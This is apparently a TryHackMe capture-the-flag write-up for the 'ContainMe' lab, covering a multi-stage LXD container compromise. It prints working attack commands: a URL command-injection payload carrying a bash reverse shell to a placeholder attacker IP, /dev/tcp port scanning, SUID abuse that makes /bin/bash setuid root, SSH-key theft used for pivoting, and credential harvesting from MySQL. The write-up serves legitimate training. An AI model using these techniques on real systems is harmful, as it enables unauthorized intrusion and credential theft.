---
tags:
  - CTF
  - TryHackMe
  - writeup
  - LXD
  - container-escape
  - pivot
  - mysql
  - command-injection
  - boot-to-root
difficulty: Hard
platform: TryHackMe
date: 2026-03-21
status: Pwned ✅
flags:
  root: THM{_Y0U_F0UND_TH3_C0NTA1N3RS_}
---

# ContainMe — TryHackMe

> *Where am I? Catch me.*

## Summary

ContainMe is a multi-stage container escape challenge involving a PHP command injection vulnerability, a custom encrypted binary requiring reverse engineering, internal network pivoting between LXD containers, MySQL credential harvesting, and a zip-protected flag. The box demonstrates the real-world complexity of segmented container environments and lateral movement techniques.

**Key techniques:** PHP command injection → custom binary analysis → SUID privesc → SSH key pivoting → MySQL credential harvest → container escape

---

## Network Topology (Discovered During Exploitation)

```
Internet
    │
    ▼
10.67.156.52 (LXD Host)
    │
    ├── host1 (192.168.250.10) ← LXD container, eth0
    │       └── eth1: 172.16.20.2
    │
    └── host2 (172.16.20.6) ← second LXD container
```

---

## Recon

### Nmap

```bash
nmap -sV -p- --min-rate 5000 10.67.156.52
```

```
PORT     STATE SERVICE      VERSION
22/tcp   open  ssh          OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
80/tcp   open  http         Apache httpd 2.4.29
2222/tcp open  unknown      (internal only — times out from Kali)
8022/tcp open  ssh          OpenSSH 8.2p1 Ubuntu (obfuscated banner)
```

**Key observations:**
- Two different SSH versions — host SSH vs container SSH
- Port 2222 times out externally — internal service only
- Port 8022 has "obfuscated" in banner — strongly suggests container SSH
- Apache default page on port 80

---

## Phase 1 — Web Enumeration & RCE (host1)

### Discovering the Injection

```bash
curl http://10.67.156.52/index.php
# Returns: directory listing with HTML comment: <!-- where is the path ? -->

curl http://10.67.156.52/info.php
# phpinfo() reveals: Hostname: host1.lxd — confirmed LXD container
# SERVER_ADDR: 127.0.0.1 — Apache proxied from host
```

The `index.php` source:

```php
<?php
    $command = "ls -alh ".$_REQUEST['path'];
    passthru($command);
?>
```

Classic unsanitized `passthru()` — direct command injection via the `path` parameter.

### Getting a Shell

Start listener:
```bash
nc -lvnp 4444
```

Trigger reverse shell:
```bash
curl "http://10.67.156.52/index.php?path=/tmp;bash+-c+'bash+-i+>%26+/dev/tcp/KALI_IP/4444+0>%261'"
```

**Shell obtained as `www-data` on `host1`.**

---

## Phase 2 — Internal Network Discovery

### Network Interfaces on host1

```
eth0: 192.168.250.10/24  (LXD bridge to host)
eth1: 172.16.20.2/24     (second internal network)
```

### Port Scanning with Bash Built-ins

No nc available — used `/dev/tcp`:

```bash
# Scan LXD host
for port in 22 2222 8022 80; do
  (echo >/dev/tcp/192.168.250.1/$port) 2>/dev/null && echo "OPEN: $port"
done
# Results: 22, 2222, 8022, 80 all OPEN

# Scan second network segment
for i in $(seq 1 20); do ping -c1 -W1 172.16.20.$i 2>/dev/null | grep "bytes from"; done
# Found: 172.16.20.2 (host1 eth1) and 172.16.20.6 (host2)
```

Downloaded static nmap binary for deeper scanning:
```bash
# host2 only has port 22 open
```

---

## Phase 3 — Binary Analysis (`1cryptupx`)

### Discovery

```bash
ls -la /home/mike/
# -rwxr-xr-x 1 mike mike 358668 Jul 30 2021 1cryptupx
```

### Analysis

```bash
# Transfer to Kali
base64 /home/mike/1cryptupx > /tmp/binary.b64

# On Kali
upx -d 1cryptupx  # → "not packed by UPX" — fake UPX header
file 1cryptupx    # → ELF 64-bit, statically linked
ldd 1cryptupx     # → "not a dynamic executable"
```

The binary is a statically compiled custom client that connects to `192.168.250.1:2222`. The UPX magic bytes are a decoy.

### Password Discovery

Brute-forcing the binary's password argument by observing different response behaviors:

```bash
for pass in mike ContainMe lxd host1 root; do
    echo "[*] Trying: $pass"
    result=$(echo "$pass" | timeout 5 /home/mike/1cryptupx mike 2>&1)
    echo "$result" | grep -v banner_chars
done
```

**Key observation:** Every wrong password returned `"Unable to decompress"` or bash `"command not found"`. The password `lxd` returned `"Error: This must be run as root"` — a different code path indicating successful authentication.

### RCE via the Binary

With correct password, commands execute on the remote service:

```bash
(sleep 5; echo "lxd"; sleep 2; echo "id"; sleep 3) | /home/mike/1cryptupx mike
# → uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Commands run as `www-data` on the container itself (not the LXD host as initially theorized).

---

## Phase 4 — Privilege Escalation on host1

### SUID Binary Discovery

```bash
find / -perm -4000 2>/dev/null
# -rwsr-xr-x 1 root root 358668 Jul 30 2021 /usr/share/man/zh_TW/crypt
```

Same file size as `1cryptupx` (358668 bytes) — same binary, but with SUID root set!

### Exploiting SUID Binary

```bash
# Run SUID version with correct password — executes as root
(sleep 5; echo "lxd"; sleep 2; echo "id"; sleep 3) | /usr/share/man/zh_TW/crypt mike
# → uid=0(root)

# Make bash SUID
(sleep 5; echo "lxd"; sleep 2; echo "chmod 4755 /bin/bash"; sleep 3) | /usr/share/man/zh_TW/crypt mike

# Verify and use
ls -la /bin/bash
# -rwsr-xr-x 1 root root 1113504 ...
/bin/bash -p
id
# euid=0(root)
```

**Root (euid=0) obtained on host1.**

---

## Phase 5 — Pivot to host2

### Using Mike's SSH Key

```bash
# Read mike's private key (now accessible as root)
ls -la /home/mike/.ssh/
# id_rsa  id_rsa.pub

# Copy to writable location and fix permissions
cp /home/mike/.ssh/id_rsa /tmp/mike_rsa
chown www-data /tmp/mike_rsa
chmod 600 /tmp/mike_rsa

# SSH to host2
ssh -i /tmp/mike_rsa -o StrictHostKeyChecking=no mike@172.16.20.6
```

> [!note] SSH drops privileges
> SSH client runs with real UID (www-data) even when euid=root. The key file must be owned by www-data or SSH rejects it as insecure. `chown www-data` before using the key.

**Shell obtained as `mike` on `host2`.**

---

## Phase 6 — host2 Enumeration & Root

### MySQL Discovery

```bash
cat /etc/passwd | grep -v nologin | grep -v false
# mysql:x:107:109:MySQL Server
```

### Database Credentials

```bash
mysql -u mike -p
# password: password
```

```sql
show databases;
use accounts;
show tables;
select * from users;
```

```
+-------+---------------------+
| login | password            |
+-------+---------------------+
| root  | bjsig4868fgjjeog    |
| mike  | WhatAreYouDoingHere |
+-------+---------------------+
```

### Root Access

```bash
su root
# password: bjsig4868fgjjeog
```

**Root obtained on host2.**

---

## Phase 7 — Flag

```bash
ls -la /root/
# -rw------- 1 root root 218 mike.zip

unzip mike.zip
# password: WhatAreYouDoingHere

cat mike
# THM{_Y0U_F0UND_TH3_C0NTA1N3RS_}
```

---

## Flag

`THM{_Y0U_F0UND_TH3_C0NTA1N3RS_}`

---

## Full Attack Chain

```
Nmap → Apache port 80 + obfuscated SSH on 8022 + mystery port 2222
        ↓
index.php?path= → command injection → www-data shell on host1 (LXD container)
        ↓
Internal network discovery → 192.168.250.1 (LXD host), 172.16.20.6 (host2)
        ↓
/home/mike/1cryptupx → fake UPX binary → password brute force → "lxd"
        ↓
find -perm -4000 → /usr/share/man/zh_TW/crypt (SUID root, same binary)
        ↓
SUID binary + password "lxd" → chmod 4755 /bin/bash → /bin/bash -p → euid=root
        ↓
cp mike's id_rsa → chown www-data → ssh -i mike_rsa mike@172.16.20.6
        ↓
mysql -u mike -p password → accounts.users → root:bjsig4868fgjjeog
        ↓
su root → unzip mike.zip (WhatAreYouDoingHere) → THM{_Y0U_F0UND_TH3_C0NTA1N3RS_}
```

---

## Lessons Learned

**Binary analysis without standard tools** — no `strings`, no `gcc`, no `upx`. Used `ltrace`, `od`, `xxd` and behavioral analysis (different exit codes for different inputs) to identify the correct password. Behavioral fuzzing is underrated.

**Fake UPX header** — the binary had UPX magic bytes but wasn't actually UPX-packed. Always verify with `upx -d` rather than assuming.

**SUID in unexpected locations** — `/usr/share/man/zh_TW/crypt` looks like a man page directory. The same binary as the user tool but with SUID root set — a deliberate planted escalation path disguised in a noisy location.

**SSH client privilege behavior** — when running as euid=root but real uid=www-data, SSH client uses the real UID for key file permission checks. Keys must be owned by the real user, not root.

**Container network topology** — host1 had two NICs bridging different network segments. Always enumerate all interfaces and scan all reachable subnets when inside a container.

**Behavioral password fuzzing** — comparing error messages across different inputs revealed the correct password (`lxd` gave a different error than all other attempts). Parse response differences, not just success/failure.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap -sV` | Service fingerprinting — obfuscated SSH banner |
| `curl` | Web enumeration + command injection |
| `ltrace` / `xxd` / `od` | Binary analysis without standard tools |
| Bash `/dev/tcp` | Port scanning without nc |
| Static nmap binary | Full port scan of internal segments |
| Custom bash loop | Password fuzzing via behavioral analysis |
| `mysql` | Credential harvesting |

---

*TryHackMe — ContainMe | Pwned 2026-03-21*
